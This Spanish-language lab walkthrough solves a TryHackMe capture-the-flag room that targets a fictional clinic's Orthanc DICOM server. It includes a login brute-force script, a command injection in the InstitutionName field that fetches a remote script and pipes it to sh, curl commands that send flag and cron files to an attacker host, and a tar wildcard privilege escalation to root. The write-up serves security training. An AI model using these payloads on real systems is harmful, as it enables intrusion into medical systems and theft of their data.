# Doctor's Orders

| **Dificultad** | Medium | **Tipo** | Sidequest (OSINT + Priv Esc) | **Slug** | `sq3-doctors-orders-4dtbmvsp` | | **Link** | [TryHackMe](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp) | | **Sección** | Advent of Cyber Tryhackme / Sidequest | | **Fuente** | texto oficial THM + guía PT-BR de RenatoCDM + anotaciones propias | | **Componentes** | OSINT / Redes sociales / DICOM / Orthanc / Inyección de comandos / Tarea cron / Escalada de privilegios | | **Impacto** | Sidequest 3 del AoC 2026: rastrear pistas en redes sociales ficticias, localizar el AE Title del PACS, enviar una imagen DICOM con inyección de comandos en Orthanc y explotar una tarea de backup para leer `root.txt` |

![Icono de la sala](<003 sidequest 3 - Doctor's Orders.png>)

---

**Contexto:** El Sheriff Hashley pide ayuda para averiguar qué le pasa al Dr. Will de la Cypher Creek Clinic. La investigación atraviesa publicaciones en redes sociales del pueblo, un perfil oculto, un console DICOM (RadiantView Modality Console) y el servidor Orthanc de la clínica. La sala pide tres respuestas: el AE Title del PACS, la prueba de usuario (`user.txt`) y la prueba de administrador (`root.txt`).

> **Nota sobre las flags completas:** las fuentes públicas consultadas (guía de RenatoCDM y write-ups de referencia) presentan las flags de usuario y root como `THM{...REDACTED...}` o con prefijos parciales (`THM{th1...}` / `THM{d4s...}`). A continuación se documentan los pasos oficiales para obtenerlas; los valores exactos deben leerse de tu propia instancia activa de la sala.

---

## Solucionario

### Sidequest 3: Doctor's Orders

**Explicación:** Primero se siguen pistas OSINT en el "Town Cryer", "Handle Hunter", "Trekkie" y "PeakBook" hasta dar con el perfil `RidgeRunner_84`, cuya contraseña sigue el patrón `palabra + año` (la palabra es "cherrypie" de las publicaciones). Tras autenticarse en PeakBook, se abre un mensaje del Dr. Will con una foto del console DICOM RadiantView Modality Console v4.2. Esa imagen revela el **Called AE Title** del PACS, su host/IP, el puerto (11112) y el **Calling AE Title** del equipo de imagen (`HAYWRD_XR1`). El primer llamado de C-ECHO confirma la asociación. Luego se envía una imagen DICOM Secondary Capture cuyo campo `InstitutionName` contiene una inyección de comandos; Orthanc ejecuta ese valor con `os.execute` sin saneamiento, lo que entrega ejecución como `orthanc` y permite leer `user.txt`. Finalmente, el directorio de archivado (`/var/lib/orthanc/archive`) es escribible por `orthanc` y una tarea cron ejecuta `tar` con `--checkpoint-action=exec`, lo que permite conseguir ejecución como root y leer `root.txt`.

#### 1. Reconocimiento de servicios

```bash
export TARGET='IP_DE_LA_LAB_MACHINE'
nmap -Pn -p- -oN portas.txt "$TARGET"
nmap -Pn -sV -p 22,8080,11112 "$TARGET"
```

- Puerto `8080/tcp`: portal web de la clínica (páginas Town Cryer, Handle Hunter, Trekkie, PeakBook).
- Puerto `11112/tcp`: asociación DICOM del servidor Orthanc.
- SSH en `22/tcp` requiere clave pública y no es necesario para el camino descrito.

#### 2. Pistas OSINT hasta el AE Title

Busca `clinic` en Town Cryer. La publicación que menciona la clínica lleva al perfil `RidgeRunner_84`. Otra discusión en `/towncryer/thread/7` explica el patrón de contraseña: una palabra de las publicaciones seguida de un año. Handle Hunter confirma la presencia del mismo identificador en más de un servicio.

Prueba variaciones de `cherrypie` con años 1970-2026 contra el formulario de login de PeakBook (`/peakbook/`, campos `login` y `password`):

```python
import os, requests

base = f"http://{os.environ['TARGET']}:8080"
session = requests.Session()
for year in range(1970, 2027):
    for stem in ("cherrypie", "Cherrypie", "CherryPie"):
        response = session.post(
            base + "/peakbook/",
            data={"login": "RidgeRunner_84", "password": stem + str(year)},
            allow_redirects=False,
            timeout=5,
        )
        if response.status_code in (301, 302, 303):
            print("Variante y año aceptados:", stem, year)
            raise SystemExit
```

Una autenticación válida redirige la petición. Guarda el bloque en `testar_peakbook.py` y ejecútalo con `python3 testar_peakbook.py`.

#### 3. AE Title del PACS (pregunta 1)

Inicia sesión en PeakBook con la combinación encontrada. Abre la conversación con **Dr Will** en `/peakbook/messages/11` y la imagen adjunta (o el enlace `/peakbook/attachment/13` autenticado). La foto del console DICOM muestra dos valores distintos:

- **Called AE Title** (del PACS) → respuesta de la primera pregunta: `CCPACS7QK2XM4RT9`
- **Calling AE Title** (del equipo de imagen): `HAYWRD_XR1`

Si `echoscu` está disponible, confirma el valor antes de responder:

```bash
export CALLED_AE='CCPACS7QK2XM4RT9'
export CALLING_AE='HAYWRD_XR1'
echoscu -v -aec "$CALLED_AE" "$TARGET" 11112
```

Una asociación aceptada y un C-ECHO exitoso confirman que el título corresponde al servicio. Usa la IP de la Lab Machine y el puerto DICOM descubierto en tu instancia actual.

> Respuesta pregunta 1 (AE title): `CCPACS7QK2XM4RT9`

#### 4. Enviar una imagen DICOM y obtener `user.txt` (pregunta 2)

Orthanc acepta imágenes por C-STORE. El callback Lua archiva la imagen recibida y lee el campo `InstitutionName`:

```lua
local site = tags["InstitutionName"] or "UNKNOWN"
os.execute(NOTIFY .. " " .. site .. " " .. instanceId)
```

Como `site` entra en un comando de shell sin tratamiento, una sustitución de comando en ese campo se ejecuta por el proceso `orthanc`.

Prepara dos terminales adicionales:

- Servidor de archivos que entregue el script `s`:

```bash
python3 -m http.server 9998 --bind 0.0.0.0
```

- Receptor HTTP para los resultados:

```bash
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer

class Receiver(BaseHTTPRequestHandler):
    def do_POST(self):
        size = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(size).decode(errors="replace")
        print(f"\n{self.path}\n{body}", flush=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK\n")

HTTPServer(("0.0.0.0", 9999), Receiver).serve_forever()
PY
```

Define `CALLBACK_IP` con una dirección de tu máquina alcanzable por el objetivo y crea `s`:

```bash
export CALLBACK_IP='IP_DE_TU_MAQUINA_ALCAlcanzable'
cat > s <<EOF
#!/bin/sh
{ id; cat /var/lib/orthanc/user.txt; } |
    curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/user
EOF
```

Envía la imagen DICOM con el script [scripts/sq3_dicom_store.py](scripts/sq3_dicom_store.py). El campo `InstitutionName` tiene límite de 64 bytes; `${IFS}` representa el espacio dentro del valor DICOM:

```bash
export INSTITUTION="$(printf '$(curl${IFS}http://%s:9998/s|sh)' "$CALLBACK_IP")"
python scripts/sq3_dicom_store.py \
  --target "$TARGET" \
  --called-ae "$CALLED_AE" \
  --calling-ae "$CALLING_AE" \
  --institution "$INSTITUTION"
```

El C-STORE debe retornar `0x0000`. El receptor muestra `uid=... (orthanc)` y el contenido de `user.txt`.

> **Nota:** la flag completa de `user.txt` aparece redactada en las fuentes públicas como `THM{th1...}`; lee el valor exacto de tu propia instancia.

> Respuesta pregunta 2 (user.txt): `THM{...redactado...}` (prefijo conocido: `THM{th1...}`)

#### 5. Explotar el backup y obtener `root.txt` (pregunta 3)

Con ejecución como `orthanc`, consulta la configuración de la tarea y los permisos del directorio de archivado. Envía otra imagen con `s` sustituido por este script de enumeración:

```bash
cat > s <<EOF
#!/bin/sh
{
  id
  cat /etc/cron.d/orthanc-backup
  cat /opt/cypher-imaging/bin/backup-archive.sh
  ls -ld /var/lib/orthanc/archive
} | curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/enum
EOF
```

La tarea ejecuta `/opt/cypher-imaging/bin/backup-archive.sh` como `root` cada cinco minutos. El script entra en `/var/lib/orthanc/archive` y llama `tar czf /var/backups/orthanc-archive.tgz *`. El directorio pertenece a `orthanc` y puede ser alterado por ese usuario. Como el `*` es expandido por el shell, archivos cuyos nombres empiezan por `--` pasan a ser interpretados por GNU tar como opciones.

Prepara un script para la próxima ejecución del cron:

```bash
cat > s <<EOF
#!/bin/sh
set -eu
cd /var/lib/orthanc/archive
cat > payload.sh <<'ROOT_PAYLOAD'
#!/bin/sh
{ id; cat /root/root.txt; } |
    curl -fsS -m 10 -X POST --data-binary @- http://$CALLBACK_IP:9999/root
ROOT_PAYLOAD
chmod 0755 payload.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh'
EOF
```

Envía otra imagen DICOM con el comando de la sección 4. Espera a la próxima ejecución de la tarea (hasta cinco minutos). El receptor debe mostrar `uid=0(root)` junto al contenido de `root.txt`.

> **Nota:** la flag completa de `root.txt` aparece redactada en las fuentes públicas como `THM{d4s...}`; lee el valor exacto de tu propia instancia.

> Respuesta pregunta 3 (root.txt): `THM{...redactado...}` (prefijo conocido: `THM{d4s...}`)

#### 6. Limpieza

Después de confirmar las tres respuestas, retira los archivos temporales del directorio de laboratorio:

```bash
cat > s <<'EOF'
#!/bin/sh
cd /var/lib/orthanc/archive || exit 1
rm -f -- '--checkpoint=1' '--checkpoint-action=exec=sh payload.sh' \
  payload.sh
EOF
```

Envía una última imagen con el comando DICOM de la sección 3 y termina los servidores locales y la Lab Machine cuando ya no los necesites.

---

| # | Pregunta | Respuesta |
| --- | --- | --- |
| 1 | What is the AE title? | `CCPACS7QK2XM4RT9` |
| 2 | What is the user.txt flag? | `THM{...redactado...}` (ver tu instancia) |
| 3 | What is the root.txt flag? | `THM{...redactado...}` (ver tu instancia) |

---

**Metodología:**

1. Enumerar puertos 8080 (web) y 11112 (DICOM/Orthanc)
2. Seguir pistas OSINT en Town Cryer / Handle Hunter / Trekkie / PeakBook hasta `RidgeRunner_84`
3. Descubrir contraseña por patrón `palabra + año` (`cherrypie` + año)
4. Autenticarse en PeakBook y leer el mensaje del Dr. Will con la foto del console DICOM
5. Extraer el **Called AE Title** del PACS (`CCPACS7QK2XM4RT9`) y confirmar con `echoscu`
6. Enviar imagen DICOM Secondary Capture con inyección de comandos en `InstitutionName` → ejecución como `orthanc` → `user.txt`
7. Enumerar `/etc/cron.d/orthanc-backup` y `/opt/cypher-imaging/bin/backup-archive.sh`
8. Abusar de la expansión de `*` en `tar` con `--checkpoint-action=exec` en `/var/lib/orthanc/archive` → ejecución como root → `root.txt`

Scripts de apoyo: [scripts/sq3_dicom_store.py](scripts/sq3_dicom_store.py) crea y envía una imagen DICOM mínima por C-STORE con el campo `InstitutionName` definido para la prueba.

**Learning chain:** OSINT (redes sociales) → contraseña `cherrypie+año` → PeakBook → foto console DICOM → AE Title PACS → C-STORE con inyección en `InstitutionName` → ejecución como `orthanc` → `user.txt` → cron `tar --checkpoint-action` → ejecución como root → `root.txt`

**Lección:** *Un campo de metadatos DICOM insertado en un comando de shell sin saneamiento es una vía directa a ejecución remota. Los directorios de archivado escribibles por un servicio de bajo privilegio, combinados con tareas cron que invocan `tar` sobre comodines sin control, permiten escalar a root mediante `--checkpoint-action`. Validar entradas, usar APIs de tar seguras y evitar directorios de trabajo escribibles por el servicio mitigan esta cadena.*

**MITRE ATT&CK:**

- T1190 - Exploit Public-Facing Application
- T1059.004 - Command and Scripting Interpreter: Unix Shell
- T1552.001 - Unsecured Credentials: Credentials In Files
- T1078.003 - Valid Accounts: Local Accounts
- T1068 - Exploitation for Privilege Escalation
- T1548.003 - Abuse Elevation Control Mechanism: Sudo and Unix Shell Configuration Modification

**Fuente:** [TryHackMe - Doctor's Orders](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp) · [Guía PT-BR de RenatoCDM](https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/main/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-03-doctors-orders.md)

---

## ?? Descargo de Responsabilidad (Disclaimer)

Este contenido se presenta exclusivamente con fines académicos y educativos.

**Sin Afiliación:** Este espacio no posee ninguna alianza, asociación, patrocinio ni vinculación oficial con TryHackMe.
**Veracidad de los Datos:** La información aquí contenida tiene un propósito ilustrativo y formativo. Los datos, políticas, precios o características de los servicios mencionados pueden variar y no son decididos por TryHackMe en este contexto.
**Referencia Oficial:** Para obtener información precisa, oficial y actualizada, se recomienda encarecidamente visitar el sitio web oficial de TryHackMe (https://tryhackme.com).
**Uso ético:** No fomentamos ni nos responsabilizamos por el uso indebido de esta información fuera de fines educativos o profesionales legítimos.
